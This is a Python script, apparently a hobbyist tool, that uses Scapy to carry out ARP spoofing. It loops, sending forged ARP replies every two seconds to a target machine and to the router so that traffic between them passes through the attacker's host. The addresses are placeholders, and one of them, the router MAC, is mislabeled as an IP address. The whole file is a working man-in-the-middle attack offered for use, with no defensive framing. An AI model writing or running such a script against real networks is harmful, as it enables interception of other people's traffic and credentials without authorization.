import scapy.all as scapy
import sys
import time
from scapy.layers.l2 import ARP

pdst='TEST MACHINE IP'
hwdst='TEST MACHINE MAC ADDRESS'
psrc='ROUTER IP/TEST MACHINE IP'
hwsrc='ATTACKER MAC'
router_mac = 'ROUTER IP ADDRESS'

def infos(pdst,hwdst,psrc,hwsrc):
    pkt = scapy.Ether(dst=hwdst)/ARP(
    op =2,
    pdst=pdst,
    hwdst=hwdst,
    psrc=psrc,
    hwsrc=hwsrc
    )
    scapy.sendp(pkt, verbose =False, iface='WIFI INTERFACE')
packets_sent = 0

try:
    while True:
        infos(pdst=pdst, hwdst=hwdst, psrc=psrc,hwsrc=hwsrc)
        infos(pdst=psrc, hwdst=router_mac, psrc=pdst,hwsrc=hwsrc)
        packets_sent+=2
        time.sleep(2)
        print(f"[+] packets sent:{packets_sent}", end='\r')
        sys.stdout.flush()
except KeyboardInterrupt:
    print("\n[+] You pressed ctrl + c so the program stopped running!")